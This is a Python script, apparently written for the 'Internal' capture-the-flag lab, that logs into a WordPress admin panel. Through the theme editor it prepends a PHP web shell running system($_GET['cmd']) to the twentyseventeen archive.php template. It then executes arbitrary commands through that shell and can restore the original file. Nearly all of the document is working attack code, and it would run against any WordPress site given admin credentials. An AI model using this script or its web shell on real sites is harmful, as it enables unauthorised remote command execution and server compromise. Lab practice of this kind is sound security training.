#!/usr/bin/env python3
"""Edit a WordPress theme template in the temporary Internal lab."""

import argparse
import getpass
from pathlib import Path

import requests
from bs4 import BeautifulSoup


SHELL = (
    "<?php if(isset($_GET['cmd'])) { header('Content-Type: text/plain'); "
    "system($_GET['cmd']); exit; } ?>\n"
)


def login(session: requests.Session, base: str, username: str) -> None:
    password = getpass.getpass(f"WordPress password for {username}: ")
    response = session.post(
        f"{base}/wp-login.php",
        data={"log": username, "pwd": password, "wp-submit": "Log In", "testcookie": "1"},
        timeout=30,
    )
    response.raise_for_status()
    if not any(name.startswith("wordpress_logged_in_") for name in session.cookies.get_dict()):
        raise SystemExit("WordPress login failed")


def editor_form(session: requests.Session, base: str):
    response = session.get(
        f"{base}/wp-admin/theme-editor.php",
        params={"file": "archive.php", "theme": "twentyseventeen"},
        timeout=30,
    )
    response.raise_for_status()
    soup = BeautifulSoup(response.text, "html.parser")
    form = soup.find("form", action="theme-editor.php", method="post")
    if form is None:
        raise SystemExit("Theme editor form not found")
    area = form.find("textarea", attrs={"name": "newcontent"})
    if area is None:
        raise SystemExit("Theme editor textarea not found")
    fields = {
        node["name"]: node.get("value", "")
        for node in form.find_all("input")
        if node.get("name")
    }
    return fields, area.text


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("action", choices=("inject", "exec", "restore"))
    parser.add_argument("--base", default="http://internal.thm/blog")
    parser.add_argument("--user", default="admin")
    parser.add_argument("--command", help="lab command for the exec action")
    parser.add_argument("--backup", type=Path, default=Path("internal_archive_original.php"))
    args = parser.parse_args()
    base = args.base.rstrip("/")
    session = requests.Session()

    if args.action == "exec":
        if not args.command:
            parser.error("exec requires --command")
        response = session.get(
            f"{base}/wp-content/themes/twentyseventeen/archive.php",
            params={"cmd": args.command},
            timeout=30,
        )
        response.raise_for_status()
        print(response.text)
        return

    login(session, base, args.user)
    fields, current = editor_form(session, base)
    if args.action == "inject":
        if current.startswith(SHELL):
            raise SystemExit("Shell already present; use exec or restore")
        if args.backup.exists():
            raise SystemExit(f"Backup already exists: {args.backup}")
        args.backup.write_text(current, encoding="utf-8")
        fields["newcontent"] = SHELL + current
    else:
        if not args.backup.is_file():
            raise SystemExit(f"Backup missing: {args.backup}")
        fields["newcontent"] = args.backup.read_text(encoding="utf-8")

    response = session.post(f"{base}/wp-admin/theme-editor.php", data=fields, timeout=30)
    response.raise_for_status()
    if "File edited successfully" not in response.text and "updated=true" not in response.url:
        raise SystemExit("Theme editor did not confirm the change")
    print("Theme updated")
    if args.action == "restore":
        args.backup.unlink()


if __name__ == "__main__":
    main()
